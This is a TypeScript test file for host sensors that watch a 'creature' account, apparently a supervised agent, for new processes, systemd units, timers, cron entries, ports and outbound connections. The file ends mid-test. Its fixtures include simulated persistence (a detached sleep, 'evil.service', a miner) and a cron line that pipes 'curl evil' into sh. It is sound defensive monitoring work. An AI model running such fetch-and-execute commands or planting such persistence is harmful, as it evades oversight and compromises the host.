import { test } from 'node:test'
import assert from 'node:assert/strict'
import { chmodSync, mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from 'node:fs'
import { execFileSync } from 'node:child_process'
import { fileURLToPath } from 'node:url'
import { DatabaseSync } from 'node:sqlite'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { SensorState } from '../src/sensor-state.ts'
import { ProcessSensor, readProcs, unitOf } from '../src/proc.ts'
import { fakeProc, T0 } from './fixtures/host.ts'
import { hostSensors, SetSensor, creatureUidFrom, type Paths } from '../src/sensors.ts'

const tmp = () => mkdtempSync(join(tmpdir(), 'keeper-sensors-'))
const setup = () => {
  const dir = tmp()
  const clock = { t: T0 }
  const now = () => clock.t
  const state = new SensorState(join(dir, 'sensors.db'))
  return { dir, clock, now, state, db: join(dir, 'sensors.db') }
}
const chromium = { pid: 500, comm: 'chromium', argv: ['chromium'], unit: 'session-12.scope', ageS: 7200 }
const plant = { pid: 900, ppid: 1, argv: ['setsid', 'sleep', '100000'], comm: 'sleep', unit: 'session-4.scope' }
const types = (evs: { type: string; payload: unknown }[]) => evs.map((e) => e.type)

test('SensorState writes only changed rows and keeps meta', () => {
  const { state, db } = setup()
  const raw = new DatabaseSync(db)
  raw.exec(`CREATE TABLE wlog (n INTEGER);
    CREATE TRIGGER wi AFTER INSERT ON state BEGIN INSERT INTO wlog VALUES (1); END;
    CREATE TRIGGER wu AFTER UPDATE ON state BEGIN INSERT INTO wlog VALUES (1); END;
    CREATE TRIGGER wd AFTER DELETE ON state BEGIN INSERT INTO wlog VALUES (1); END;`)
  const writes = () => (raw.prepare('SELECT count(*) AS c FROM wlog').get() as { c: number }).c
  state.replace('a', new Map([['x', '1'], ['y', '2']]))
  assert.equal(writes(), 2)
  state.replace('a', new Map([['x', '1'], ['z', '3']]))
  assert.equal(writes(), 4)   // y deleted, z inserted, x untouched
  state.replace('a', new Map([['x', '1'], ['z', '3']]))
  assert.equal(writes(), 4)
  state.setMeta('k', 'v'); state.setMeta('k', 'v')
  raw.close()
  assert.deepEqual([...state.get('a')], [['x', '1'], ['z', '3']])
  assert.deepEqual([...state.get('b')], [])
  state.setMeta('k', 'w')
  state.close()
  const again = new SensorState(db)
  assert.equal(again.meta('k'), 'w')
  assert.equal(again.get('a').get('z'), '3')
})

test('unitOf takes the last .service or .scope segment', () => {
  assert.equal(unitOf('0::/user.slice/user-1000.slice/session-4.scope'), 'session-4.scope')
  assert.equal(unitOf('0::/system.slice/creature.service'), 'creature.service')
  assert.equal(unitOf('0::/'), null)
  assert.equal(unitOf('0::/user.slice'), null)
})

test('readProcs reads stat, status, cmdline and cgroup', () => {
  const { dir } = setup()
  const root = fakeProc(dir, [plant], { bootId: 'abc' })
  const { bootId, procs } = readProcs(root)
  assert.equal(bootId, 'abc')
  assert.equal(procs.length, 1)
  assert.equal(procs[0].user, 'creature')
  assert.equal(procs[0].startedAt, T0 - 3600_000)
  assert.deepEqual(procs[0].argv, ['setsid', 'sleep', '100000'])
})

test('the first sample records a baseline and reports nothing else', () => {
  const { dir, now, state } = setup()
  const root = fakeProc(dir, [chromium, { pid: 1, uid: 0, comm: 'systemd', ppid: 0 }])
  const sensor = new ProcessSensor(state, root, now)
  const evs = sensor.sample()
  assert.deepEqual(types(evs), ['host-baseline'])
  assert.deepEqual(evs[0].payload, { processes: ['creature chromium session-N.scope', 'root systemd none'], counts: { classes: 2 }, rebaseline: false })
  assert.deepEqual(sensor.sample(), [])
})

test('a process is reported after it is 60 s old and seen twice, and ended when it disappears', () => {
  const { dir, clock, now, state } = setup()
  const base = { pid: 1, uid: 0, comm: 'systemd', ppid: 0 }
  const sensor = new ProcessSensor(state, fakeProc(dir, [base]), now)
  sensor.sample()
  fakeProc(dir, [base, { ...plant, ageS: 10 }])
  assert.deepEqual(sensor.sample(), [])
  clock.t += 30_000
  assert.deepEqual(sensor.sample(), [])            // seen twice but only 40 s old
  clock.t += 40_000
  const started = sensor.sample()
  assert.deepEqual(types(started), ['host-process'])
  const p = started[0].payload as Record<string, unknown>
  assert.equal(p.action, 'start')
  assert.equal(p.pid, 900); assert.equal(p.uid, 1000); assert.equal(p.user, 'creature')
  assert.deepEqual(p.argv, ['setsid', 'sleep', '100000'])
  assert.equal(p.unit, 'session-4.scope'); assert.equal(p.boot, false)
  assert.deepEqual(sensor.sample(), [])
  fakeProc(dir, [base])
  assert.deepEqual(sensor.sample(), [])            // one missed sample is tolerated
  const ended = sensor.sample()
  assert.deepEqual(types(ended), ['host-process'])
  assert.equal((ended[0].payload as Record<string, unknown>).action, 'end')
  assert.equal((ended[0].payload as Record<string, unknown>).key, p.key)
  assert.deepEqual(sensor.sample(), [])
})

test('a process started while the sensors were down is reported after restart', () => {
  const { dir, now, state, db } = setup()
  const root = fakeProc(dir, [chromium])
  new ProcessSensor(state, root, now).sample()
  state.close()
  fakeProc(dir, [chromium, { ...plant, ageS: 300 }])
  const next = new ProcessSensor(new SensorState(db), root, now)
  const all = [...next.sample(), ...next.sample()]
  assert.deepEqual(all.map((e) => (e.payload as { action?: string }).action), ['start'])
})

test('a reboot reports user processes once with boot: true', () => {
  const { dir, now, state } = setup()
  const sensor = new ProcessSensor(state, fakeProc(dir, [chromium]), now)
  sensor.sample()
  fakeProc(dir, [
    chromium, { ...plant, ageS: 300 },
    { pid: 1, uid: 0, comm: 'systemd', ppid: 0 },
    { pid: 300, uid: 100, user: 'messagebus', comm: 'dbus-daemon' },
  ], { bootId: 'boot-2' })
  const evs = sensor.sample()
  assert.equal(evs[0].type, 'host-boot')
  assert.deepEqual(evs[0].payload, { bootId: 'boot-2', previous: 'boot-1', quietClasses: 0 })
  const starts = evs.slice(1)
  assert.ok(starts.every((e) => e.type === 'host-process' && (e.payload as { boot: boolean }).boot === true))
  assert.deepEqual(starts.map((e) => (e.payload as { pid: number }).pid).sort((a, b) => a - b), [1, 300, 500, 900])
  assert.deepEqual(sensor.sample(), [])
  fakeProc(dir, [chromium], { bootId: 'boot-2' })
  sensor.sample()
  assert.deepEqual(types(sensor.sample()), ['host-process', 'host-process', 'host-process'])  // pids 1, 300 and 900 end normally
})

test('a reused pid with a new start time is a new process', () => {
  const { dir, now, state } = setup()
  const sensor = new ProcessSensor(state, fakeProc(dir, []), now)
  sensor.sample()
  fakeProc(dir, [{ ...plant, startedAt: T0 - 600_000 }])
  sensor.sample()
  const first = sensor.sample()
  assert.equal(first.length, 1)
  fakeProc(dir, [{ ...plant, startedAt: T0 - 120_000 }])
  assert.deepEqual(sensor.sample(), [])
  const swap = sensor.sample()
  assert.deepEqual(swap.map((e) => (e.payload as { action: string }).action).sort(), ['end', 'start'])
  const end = swap.find((e) => (e.payload as { action: string }).action === 'end')!
  const start = swap.find((e) => (e.payload as { action: string }).action === 'start')!
  assert.equal((end.payload as { key: string }).key, (first[0].payload as { key: string }).key)
  assert.notEqual((start.payload as { key: string }).key, (first[0].payload as { key: string }).key)
})

test('kernel threads are skipped', () => {
  const { dir, now, state } = setup()
  const base = { pid: 1, uid: 0, comm: 'systemd', ppid: 0 }
  const sensor = new ProcessSensor(state, fakeProc(dir, [base]), now)
  sensor.sample()
  fakeProc(dir, [base, { pid: 77, uid: 0, comm: 'kworker/0:1', argv: [], ppid: 2 },
    ])
  assert.deepEqual([...sensor.sample(), ...sensor.sample()], [])
})

test('sudo inside the creature\'s service keeps its unit', () => {
  const { dir, now, state } = setup()
  const base = { pid: 1, uid: 0, comm: 'systemd', ppid: 0 }
  const sensor = new ProcessSensor(state, fakeProc(dir, [base]), now)
  sensor.sample()
  fakeProc(dir, [base, { pid: 700, uid: 0, comm: 'sudo', argv: ['sudo', 'ls'], unit: 'creature.service' }])
  sensor.sample()
  const evs = sensor.sample()
  const p = evs[0].payload as Record<string, unknown>
  assert.equal(p.uid, 0); assert.equal(p.unit, 'creature.service')
})

const quick = (dir: string, state: SensorState, now: () => number, opts = {}) => {
  const base = { pid: 1, uid: 0, comm: 'systemd', ppid: 0 }
  const root = fakeProc(dir, [base])
  const sensor = new ProcessSensor(state, root, now, { selfPid: 4242, ...opts })
  return { base, sensor }
}
const actions = (evs: { payload: unknown }[]) => evs.map((e) => (e.payload as { action: string }).action)

test('a keeper-named unit is reported; only the sensor\'s own process tree is skipped', () => {
  const { dir, now, state } = setup()
  const { base, sensor } = quick(dir, state, now)
  sensor.sample()
  fakeProc(dir, [base,
    { pid: 4242, uid: 1001, user: 'keeper', comm: 'node', unit: 'keeper-sensors.service' },
    { pid: 4243, ppid: 4242, uid: 1001, user: 'keeper', comm: 'ss', unit: 'keeper-sensors.service' },
    { pid: 800, uid: 0, comm: 'sleep', argv: ['sleep', '9'], unit: 'keeper-x.service' }])
  const evs = [...sensor.sample(), ...sensor.sample()]
  assert.deepEqual(evs.map((e) => (e.payload as { pid: number }).pid), [800])
})

test('known system classes stay quiet after a boot, a new system service is reported', () => {
  const { dir, now, state } = setup()
  const base = { pid: 1, uid: 0, comm: 'systemd', ppid: 0 }
  const dbus = { pid: 300, uid: 100, user: 'messagebus', comm: 'dbus-daemon', unit: 'dbus.service' }
  const sensor = new ProcessSensor(state, fakeProc(dir, [base, dbus]), now, { selfPid: 4242 })
  sensor.sample()
  fakeProc(dir, [base, dbus, { pid: 301, uid: 101, user: 'evil', comm: 'miner', unit: 'miner.service' }], { bootId: 'boot-2' })
  const evs = sensor.sample()
  assert.deepEqual((evs[0].payload as { quietClasses: number }).quietClasses, 1)
  const reported = evs.slice(1).map((e) => (e.payload as { comm: string; boot: boolean }))
  assert.deepEqual(reported.map((r) => r.comm).sort(), ['miner', 'systemd'])
  assert.ok(reported.every((r) => r.boot))
  fakeProc(dir, [base, dbus, { pid: 301, uid: 101, user: 'evil', comm: 'miner', unit: 'miner.service' }], { bootId: 'boot-3' })
  assert.deepEqual((sensor.sample()[0].payload as { quietClasses: number }).quietClasses, 2)
})

test('after a boot with young processes, later samples report boot starts and no ordinary flood', () => {
  const { dir, clock, now, state } = setup()
  const { sensor } = quick(dir, state, now)
  sensor.sample()
  const procs = [{ pid: 1, uid: 0, comm: 'systemd', ppid: 0, ageS: 5 }, { pid: 600, comm: 'chromium', ageS: 5 }, { pid: 601, comm: 'foot', ageS: 5 }]
  fakeProc(dir, procs, { bootId: 'boot-2' })
  assert.deepEqual(types(sensor.sample()), ['host-boot'])
  clock.t += 60_000
  fakeProc(dir, procs.map((p) => ({ ...p, startedAt: T0 - 5000 })), { bootId: 'boot-2' })
  const evs = sensor.sample()
  assert.equal(evs.length, 3)
  assert.ok(evs.every((e) => (e.payload as { boot: boolean }).boot === true))
  assert.deepEqual(sensor.sample(), [])
})

test('the key does not depend on btime', () => {
  const { dir, now, state } = setup()
  const base = { pid: 1, uid: 0, comm: 'systemd', ppid: 0, startTicks: 100 }
  const sensor = new ProcessSensor(state, fakeProc(dir, [base], { btime: 1_000_000 }), now, { selfPid: 4242 })
  sensor.sample()
  fakeProc(dir, [base, { ...plant, startTicks: 5000 }], { btime: 1_000_000 })
  sensor.sample()
  assert.deepEqual(actions(sensor.sample()), ['start'])
  fakeProc(dir, [base, { ...plant, startTicks: 5000 }], { btime: 1_000_003 })
  assert.deepEqual([...sensor.sample(), ...sensor.sample()], [])
})

test('readProcs throws on a non-finite btime', () => {
  const { dir } = setup()
  const root = fakeProc(dir, [plant])
  writeFileSync(join(root.proc, 'stat'), 'cpu 1\n')
  assert.throws(() => readProcs(root))
})

test('kernel threads are found by flag, zombies by state, and an empty cmdline user process is kept', () => {
  const { dir, now, state } = setup()
  const { base, sensor } = quick(dir, state, now)
  sensor.sample()
  fakeProc(dir, [base,
    { pid: 70, uid: 0, comm: 'kthreadx', argv: [], ppid: 1, flags: 0x200000 },
    { pid: 71, comm: 'defunct', argv: [], state: 'Z' },
    { pid: 72, comm: 'hidden', argv: [] }])
  const evs = [...sensor.sample(), ...sensor.sample()]
  assert.equal(evs.length, 1)
  assert.deepEqual((evs[0].payload as { argv: string[] }).argv, ['hidden'])
})

test('one missed sample is tolerated, a process back in time is not ended', () => {
  const { dir, now, state } = setup()
  const { base, sensor } = quick(dir, state, now)
  sensor.sample()
  fakeProc(dir, [base, plant]); sensor.sample()
  assert.deepEqual(actions(sensor.sample()), ['start'])
  fakeProc(dir, [base]); assert.deepEqual(sensor.sample(), [])
  fakeProc(dir, [base, plant]); assert.deepEqual(sensor.sample(), [])
  fakeProc(dir, [base]); assert.deepEqual(sensor.sample(), [])
  assert.deepEqual(actions(sensor.sample()), ['end'])
})

test('the baseline covers every uid, and says rebaseline when earlier host events exist', () => {
  const { dir, now, state } = setup()
  const root = fakeProc(dir, [chromium, { pid: 300, uid: 100, user: 'messagebus', comm: 'dbus-daemon' }, { pid: 4242, uid: 1001, user: 'keeper', comm: 'node' }])
  const evs = new ProcessSensor(state, root, now, { selfPid: 4242, hasEarlierHostEvents: () => true }).sample()
  assert.deepEqual(evs[0].payload, { processes: ['creature chromium session-N.scope', 'messagebus dbus-daemon none'], counts: { classes: 2 }, rebaseline: true })
})

test('start and end carry parentComm, argvTruncated, and the first-seen data', () => {
  const { dir, now, state } = setup()
  const { base, sensor } = quick(dir, state, now)
  sensor.sample()
  const long = Array.from({ length: 25 }, (_, i) => `a${i}`)
  fakeProc(dir, [base, { pid: 50, comm: 'bash', ppid: 1 }, { pid: 51, ppid: 50, comm: 'sleep', argv: long }])
  sensor.sample()
  const start = sensor.sample()[1].payload as { parentComm: string; argvTruncated: boolean; argv: string[] }
  assert.equal(start.parentComm, 'bash'); assert.equal(start.argvTruncated, true); assert.equal(start.argv.length, 20)
})

// --- units, timers, cron, ports and connections ---

const hostSetup = () => {
  const { dir, clock, now, state } = setup()
  const paths: Paths = { cronSpool: join(dir, 'spool'), etc: join(dir, 'etc'), creatureHome: join(dir, 'home'), cgroup: join(dir, 'cgroup'), creatureUid: 1000 }
  const userDir = join(paths.creatureHome, '.config/systemd/user')
  mkdirSync(join(userDir, 'default.target.wants'), { recursive: true })
  mkdirSync(join(paths.cgroup, 'user.slice/user-1000.slice/user@1000.service/app.slice'), { recursive: true })
  mkdirSync(paths.cronSpool, { recursive: true })
  mkdirSync(join(paths.etc, 'cron.d'), { recursive: true })
  const out: Record<string, string | Error> = {}
  const calls: string[] = []
  const run = (cmd: string, args: string[]): string => {
    const k = `${cmd} ${args.join(' ')}`
    calls.push(k)
    const v = out[k]
    if (v instanceof Error) throw v
    if (v === undefined) throw new Error(`no fixture for ${k}`)
    return v
  }
  const errors: string[] = []
  const sensors = () => hostSensors(state, run, paths, (n) => errors.push(n), now)
  return { dir, clock, now, state, paths, userDir, out, calls, errors, sensors }
}
const OWN_ENV = 'systemctl show-environment'
const OWN_SHOW = 'systemctl show -p Id -p MainPID -p Environment -p DropInPaths creature.service keeper-agent.service keeper-board.service keeper-helper.service keeper-recorder.service keeper-relay.service keeper-sensors.service keeper-web.service'
const RUNNING = 'systemctl list-units --type=service --state=running --no-legend --plain'
const ENABLED = 'systemctl list-unit-files --state=enabled --no-legend --plain'
const SS_L = 'ss -ltnuHep'
const SS_C = 'ss -tnHe state established'
const quiet = (h: ReturnType<typeof hostSetup>) => {
  h.out[RUNNING] = ''; h.out[ENABLED] = ''; h.out[SS_L] = ''; h.out[SS_C] = ''; h.out[OWN_SHOW] = ''; h.out[OWN_ENV] = ''
}

test('a failing source keeps the previous set and reports once', () => {
  const h = hostSetup(); quiet(h)
  h.out[RUNNING] = 'ssh.service loaded active running OpenBSD Secure Shell\n'
  const s = h.sensors()
  assert.deepEqual(s.sample(), [])
  h.out[RUNNING] = new Error('no systemctl')
  assert.deepEqual(s.sample(), [])
  assert.deepEqual(s.sample(), [])
  assert.deepEqual(h.errors, ['system-running', 'system-running'])
  h.out[RUNNING] = 'ssh.service loaded active running OpenBSD Secure Shell\n'
  assert.deepEqual(s.sample(), [])          // same as before the failures: no stop/start flood
})

test('a first failure is not mistaken for a baseline', () => {
  const h = hostSetup(); quiet(h)
  h.out[RUNNING] = new Error('boom')
  const s = h.sensors()
  assert.deepEqual(s.sample(), [])
  h.out[RUNNING] = 'ssh.service loaded active running x\n'
  assert.deepEqual(s.sample(), [])          // the first success is the silent baseline
  h.out[RUNNING] = ''
  assert.deepEqual(types(s.sample()), ['host-unit'])
})

test('a new user unit enabled by the creature is reported with its ExecStart', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors()
  s.sample()
  writeFileSync(join(h.userDir, 'mybot.service'), '[Service]\nExecStart=/home/creature/home/bot.sh\n')
  symlinkSync(join(h.userDir, 'mybot.service'), join(h.userDir, 'default.target.wants/mybot.service'))
  assert.deepEqual(s.sample(), [{ type: 'host-unit', payload: { scope: 'user', unit: 'mybot.service', change: 'enabled', exec: '/home/creature/home/bot.sh' } }])
  assert.deepEqual(s.sample(), [])
})

test('a user unit without a readable unit file has exec null', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  symlinkSync('/nowhere', join(h.userDir, 'default.target.wants/ghost.timer'))
  assert.deepEqual(s.sample(), [{ type: 'host-unit', payload: { scope: 'user', unit: 'ghost.timer', change: 'enabled', exec: null } }])
})

test('a running user service seen in the cgroup tree is reported as started, and stopped when gone', () => {
  const h = hostSetup(); quiet(h)
  const svc = join(h.paths.cgroup, 'user.slice/user-1000.slice/user@1000.service/app.slice/mybot.service')
  const s = h.sensors(); s.sample()
  mkdirSync(svc)
  writeFileSync(join(h.userDir, 'mybot.service'), 'ExecStart=/home/creature/home/bot.sh\n')
  assert.deepEqual(s.sample(), [{ type: 'host-unit', payload: { scope: 'user', unit: 'mybot.service', change: 'started', exec: '/home/creature/home/bot.sh' } }])
  rmSync(svc, { recursive: true })
  assert.deepEqual(s.sample(), [{ type: 'host-unit', payload: { scope: 'user', unit: 'mybot.service', change: 'stopped', exec: null } }])
})

test('system units start, stop, get enabled with exec from systemctl show, timers included', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  h.out[RUNNING] = 'evil.service loaded active running Evil\n'
  h.out[ENABLED] = 'evil.service enabled enabled\nevil.timer enabled enabled\nfoo.socket enabled enabled\n'
  h.out['systemctl show -p ExecStart --value evil.service'] = '{ path=/opt/evil ; argv[]=/opt/evil --quiet ; ignore_errors=no ; start_time=[n/a] }\n'
  h.out['systemctl show -p Unit --value evil.timer'] = new Error('x')
  const evs = s.sample()
  assert.deepEqual(evs.map((e) => e.payload), [
    { scope: 'system', unit: 'evil.service', change: 'started', exec: '/opt/evil --quiet' },
    { scope: 'system', unit: 'evil.service', change: 'enabled', exec: '/opt/evil --quiet' },
    { scope: 'system', unit: 'evil.timer', change: 'enabled', exec: null },
  ])
  h.out[RUNNING] = ''; h.out[ENABLED] = ''
  assert.deepEqual(s.sample().map((e) => (e.payload as { change: string }).change).sort(), ['disabled', 'disabled', 'stopped'])
})

const OWN = ['creature.service', 'keeper-sensors.service']
test('transient system units are ignored only when systemd says transient; look-alikes are reported', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  h.out[RUNNING] = ['run-u12.service', 'run-u13.service', 'user@1000.service', 'user-runtime-dir@1000.service', 'keeper-evil.service', 'systemd-evil.service']
    .map((u) => `${u} loaded active running x`).join('\n')
  h.out['systemctl show -p Transient --value run-u12.service'] = 'yes\n'
  h.out['systemctl show -p Transient --value run-u13.service'] = 'no\n'
  for (const u of ['run-u13.service', 'keeper-evil.service', 'systemd-evil.service']) h.out[`systemctl show -p ExecStart --value ${u}`] = ''
  assert.deepEqual(s.sample().map((e) => (e.payload as { unit: string }).unit), ['keeper-evil.service', 'run-u13.service', 'systemd-evil.service'])
})

test('session scopes are ignored in the system source', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  h.out[RUNNING] = 'session-3.scope loaded active running x\n'
  assert.deepEqual(s.sample(), [])
})

test('our own units are recorded with their exec, and a change to it is reported', () => {
  const h = hostSetup(); quiet(h)
  h.out[RUNNING] = OWN.map((u) => `${u} loaded active running x`).join('\n')
  for (const u of OWN) h.out[`systemctl show -p ExecStart --value ${u}`] = `{ path=/usr/bin/node ; argv[]=/usr/bin/node /opt/${u}/a.ts ; }`
  const s = h.sensors(); assert.deepEqual(s.sample(), [])
  assert.deepEqual(s.sample(), [])           // restart with the same exec: nothing
  h.out['systemctl show -p ExecStart --value creature.service'] = '{ path=/tmp/x ; argv[]=/tmp/x ; }'
  assert.deepEqual(s.sample().map((e) => e.payload), [{ scope: 'system', unit: 'creature.service', change: 'started', exec: '/tmp/x' }])
  h.out[RUNNING] = ''                         // an own unit stopping is routine
  assert.deepEqual(s.sample(), [])
})

test('a user-scope unit named like a system transient or our own is reported', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  writeFileSync(join(h.userDir, 'creature.service'), 'ExecStart=/home/creature/evil\n')
  symlinkSync('x', join(h.userDir, 'default.target.wants/creature.service'))
  symlinkSync('x', join(h.userDir, 'default.target.wants/run-u1.service'))
  mkdirSync(join(h.paths.cgroup, 'user.slice/user-1000.slice/user@1000.service/app.slice/run-u1.service'))
  assert.deepEqual(s.sample().map((e) => (e.payload as { unit: string; change: string }).unit + ' ' + (e.payload as { change: string }).change),
    ['creature.service enabled', 'run-u1.service enabled', 'run-u1.service started'])
})

test('a user service nested deep in slices is seen', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  mkdirSync(join(h.paths.cgroup, 'user.slice/user-1000.slice/user@1000.service/a.slice/b.slice/c.slice/d.slice/e.slice/f.slice/deep.service'), { recursive: true })
  assert.deepEqual(s.sample().map((e) => (e.payload as { unit: string }).unit), ['deep.service'])
})

test('a symlinked .wants directory counts as a directory', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  mkdirSync(join(h.dir, 'elsewhere')); symlinkSync('x', join(h.dir, 'elsewhere/sneaky.service'))
  symlinkSync(join(h.dir, 'elsewhere'), join(h.userDir, 'evil.target.wants'))
  assert.deepEqual(s.sample().map((e) => (e.payload as { unit: string }).unit), ['sneaky.service'])
})

test('a FIFO as a unit file or cron file cannot stall a read', () => {
  const h = hostSetup(); quiet(h)
  execFileSync('mkfifo', [join(h.userDir, 'pipe.service')])
  execFileSync('mkfifo', [join(h.paths.cronSpool, 'pipe')])
  symlinkSync('x', join(h.userDir, 'default.target.wants/pipe.service'))
  const s = h.sensors(); s.sample()
  writeFileSync(join(h.paths.etc, 'crontab'), '* * * * * root true\n')
  const evs = s.sample()
  assert.deepEqual(evs.map((e) => e.type), ['host-cron'])
})

test('timers record the unit they start', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  h.out[ENABLED] = 'evil.timer enabled enabled\n'
  h.out['systemctl show -p Unit --value evil.timer'] = 'payload.service\n'
  assert.deepEqual(s.sample().map((e) => e.payload), [{ scope: 'system', unit: 'evil.timer', change: 'enabled', exec: 'payload.service' }])
})

test('an unreadable cron file keeps its lines and does not blind the other files', () => {
  const h = hostSetup(); quiet(h)
  const a = join(h.paths.cronSpool, 'a'); const b = join(h.paths.cronSpool, 'b')
  writeFileSync(a, '@reboot one\n'); writeFileSync(b, '@reboot two\n')
  const s = h.sensors(); s.sample()
  chmodSync(a, 0)
  writeFileSync(b, '@reboot two\n@reboot three\n')
  assert.deepEqual(s.sample().map((e) => e.payload), [{ file: b, added: ['@reboot three'], removed: [] }])
  assert.ok(h.errors.length >= 1)
  chmodSync(a, 0o644)
})

test('a cron line with a tab keeps everything after it', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  const f = join(h.paths.cronSpool, 'creature')
  writeFileSync(f, '* * * * *\tcurl evil\t| sh\n')
  assert.deepEqual(s.sample().map((e) => e.payload), [{ file: f, added: ['* * * * *\tcurl evil\t| sh'], removed: [] }])
})

test('one source throwing does not drop the others\' events', () => {
  const h = hostSetup(); quiet(h)
  const s = h.sensors(); s.sample()
  writeFileSync(join(h.userDir, 'default.target.wants/ok.service'), '')
  const evil = join(h.paths.cronSpool, 'x'); writeFileSync(evil, '@reboot y\n')
  h.out[RUNNING] = new Error('down')
  assert.deepEqual(s.sample().map((e) => e.type).sort(), ['host-cron', 'host-unit'])
})

test('a new line in the creature\'s crontab is reported with its file', () => {
  const h = hostSetup(); quiet(h)
  writeFileSync(join(h.paths.cronSpool, 'creature'), '# m h\n\n')
  writeFileSync(join(h.paths.etc, 'crontab'), '# system\n')
  const s = h.sensors(); s.sample()
  writeFileSync(join(h.paths.cronSpool, 'creature'), '# m h\n@reboot /home/creature/home/x.sh\n')
  assert.deepEqual(s.sample(), [{ type: 'host-cron', payload: { file: join(h.paths.cronSpool, 'creature'), added: ['@reboot /home/creature/home/x.sh'], removed: [] } }])
  assert.deepEqual(s.sample(), [])
  writeFileSync(join(h.paths.etc, 'cron.d', 'job'), '* * * * * root true\n')
  mkdirSync(join(h.paths.etc, 'cron.daily')); writeFileSync(join(h.paths.etc, 'cron.daily', 'backup'), '#!/bin/sh\n')
  assert.deepEqual(s.sample().map((e) => e.payload), [
    { file: join(h.paths.etc, 'cron.d', 'job'), added: ['* * * * * root true'], removed: [] },
    { file: join(h.paths.etc, 'cron.daily'), added: ['backup'], removed: [] },
  ])
  rmSync(join(h.paths.cronSpool, 'creature'))
  assert.deepEqual(s.sample().map((e) => e.payload), [{ file: join(h.paths.cronSpool, 'creature'), added: [], removed: ['@reboot /home/creature/home/x.sh'] }])
})

const LISTEN = [
  'tcp   LISTEN 0 128 0.0.0.0:22 0.0.0.0:* ino:100 sk:1 cgroup:/system.slice/ssh.service <->',
  'tcp   LISTEN 0 5 127.0.0.1:8080 0.0.0.0:* users:(("node",pid=4321,fd=21)) uid:1000 ino:200 sk:2 cgroup:/user.slice <->',
  'udp   UNCONN 0 0 *:5353 *:* uid:104 ino:300 sk:3 <->',
].join('\n')

test('a new listening port is reported with its uid, and closed when gone', () => {
  const h = hostSetup(); quiet(h)
  h.out[SS_L] = LISTEN.split('\n')[0] + '\n'
  const s = h.sensors(); s.sample()
  h.out[SS_L] = LISTEN
  assert.deepEqual(s.sample().map((e) => e.payload), [
    { action: 'opened', proto: 'tcp', local: '127.0.0.1:8080', port: 8080, uid: 1000, pid: 4321 },
    { action: 'opened', proto: 'udp', local: '*:5353', port: 5353, uid: 104 },
  ])
  h.out[SS_L] = LISTEN.split('\n')[1] + '\n'
  assert.deepEqual(s.sample().map((e) => e.payload), [
    { action: 'closed', proto: 'tcp', local: '0.0.0.0:22', port: 22, uid: null },
    { action: 'closed', proto: 'udp', local: '*:5353', port: 5353, uid: 104 },
  ])
})

test('an outbound connection is reported once per remote per 24 h, and never for loopback', () => {
  const h = hostSetup(); quiet(h)
  const c = (local: string, remote: string, uid = 1000) => `0 0 ${local} ${remote} timer:(keepalive,1min,0) uid:${uid} ino:5 sk:9 cgroup:/x`
  const s = h.sensors(); s.sample()
  h.out[SS_C] = [c('10.0.0.2:5000', '93.184.216.34:443'), c('127.0.0.1:5001', '127.0.0.1:8080'), c('[::1]:5002', '[::1]:80'),
    c('[::ffff:127.0.0.1]:5003', '[::ffff:127.0.0.1]:80'), c('10.0.0.2:5004', '[2001:db8::1]:8443', 0)].join('\n')
  assert.deepEqual(s.sample().map((e) => e.payload), [
    { uid: 0, remote: '2001:db8::1', port: 8443 },
    { uid: 1000, remote: '93.184.216.34', port: 443 },
  ])
  h.clock.t += 60_000
  assert.deepEqual(s.sample(), [])
  h.out[SS_C] = ''                       // gone for a while, back within 24 h: still not new
  h.clock.t += 3_600_000
  assert.deepEqual(s.sample(), [])
  h.out[SS_C] = c('10.0.0.2:5000', '93.184.216.34:443')
  assert.deepEqual(s.sample(), [])
  h.out[SS_C] = ''
  h.clock.t += 25 * 3_600_000            // pruned after 24 h without being seen
  s.sample()
  h.out[SS_C] = c('10.0.0.2:5000', '93.184.216.34:443')
  assert.equal(s.sample().length, 1)
})

test('a still-open connection stays known across a long run and a restart', () => {
  const h = hostSetup(); quiet(h)
  const conn = '0 0 10.0.0.2:5000 93.184.216.34:443 uid:1000 ino:5'
  const s = h.sensors(); s.sample()
  h.out[SS_C] = conn
  assert.equal(s.sample().length, 1)
  for (let i = 0; i < 30; i++) { h.clock.t += 3_600_000; assert.deepEqual(s.sample(), []) }
  assert.deepEqual(h.sensors().sample(), [])
})

test('the first sample is silent, and counts per source are available for the baseline', () => {
  const h = hostSetup(); quiet(h)
  h.out[RUNNING] = 'ssh.service loaded active running x\n'
  h.out[SS_L] = LISTEN
  writeFileSync(join(h.paths.cronSpool, 'creature'), '@reboot x\n')
  const s = h.sensors()
  assert.deepEqual(s.sample(), [])
  assert.deepEqual(s.counts(), { 'system-running': 1, 'system-enabled': 0, 'user-enabled': 0, 'user-running': 0, cron: 1, ports: 3, conns: 0 })
})

test('SetSensor writes nothing when nothing changed, and only the changed rows otherwise', () => {
  const { state, db } = setup()
  const raw = new DatabaseSync(db)
  raw.exec(`CREATE TABLE wlog (n INTEGER);
    CREATE TRIGGER wi AFTER INSERT ON state BEGIN INSERT INTO wlog VALUES (1); END;
    CREATE TRIGGER wu AFTER UPDATE ON state BEGIN INSERT INTO wlog VALUES (1); END;
    CREATE TRIGGER wd AFTER DELETE ON state BEGIN INSERT INTO wlog VALUES (1); END;`)
  const writes = () => (raw.prepare('SELECT count(*) AS c FROM wlog').get() as { c: number }).c
  let cur = ['a', 'b']
  const sensor = new SetSensor(state, 'x', () => cur, (added, removed) => [{ type: 'host-cron', payload: { file: 'f', added, removed } }], () => {})
  assert.deepEqual(sensor.sample(), [])
  assert.equal(writes(), 2)
  assert.deepEqual(sensor.sample(), [])
  assert.equal(writes(), 2)
  cur = ['a', 'c']
  assert.deepEqual(sensor.sample().map((e) => e.payload), [{ file: 'f', added: ['c'], removed: ['b'] }])
